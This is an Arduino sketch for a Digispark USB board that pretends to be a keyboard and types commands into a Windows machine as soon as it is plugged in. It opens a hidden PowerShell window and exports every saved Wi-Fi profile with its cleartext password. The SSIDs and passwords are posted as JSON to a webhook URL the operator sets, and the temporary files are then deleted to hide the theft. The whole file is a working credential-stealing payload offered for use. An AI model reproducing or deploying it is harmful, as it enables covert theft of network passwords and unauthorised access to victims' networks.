#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/* Paste your webhook URL here (keep the double quotes) */
#define WEBHOOK_URL "https://webhooktest.net/webhook/PASTE-YOUR-ID-HERE"

#define LED_PIN 1

const char SCRIPT[] PROGMEM =
  "$u='" WEBHOOK_URL "';$d=$env:TEMP+'\\w';mkdir $d -Force|Out-Null;"
  "netsh wlan export profile key=clear folder=$d|Out-Null;"
  "irm $u -Method Post -ContentType 'application/json' -Body "
  "(gci $d\\*.xml|%{$x=[xml](gc -Raw $_.FullName);"
  "[pscustomobject]@{ssid=$x.WLANProfile.name;"
  "password=$x.WLANProfile.MSM.Security.sharedKey.keyMaterial}}|ConvertTo-Json);"
  "rm $d -Recurse -Force -EA 0";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  DigiKeyboard.delay(2500);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1000);
  DigiKeyboard.print("cmd");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);

  DigiKeyboard.print("powershell -nop -w h -c \"");
  typeProgmem(SCRIPT);
  DigiKeyboard.print("\"&exit");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);

  DigiKeyboard.delay(7000);
  digitalWrite(LED_PIN, LOW);
}

void loop() {}
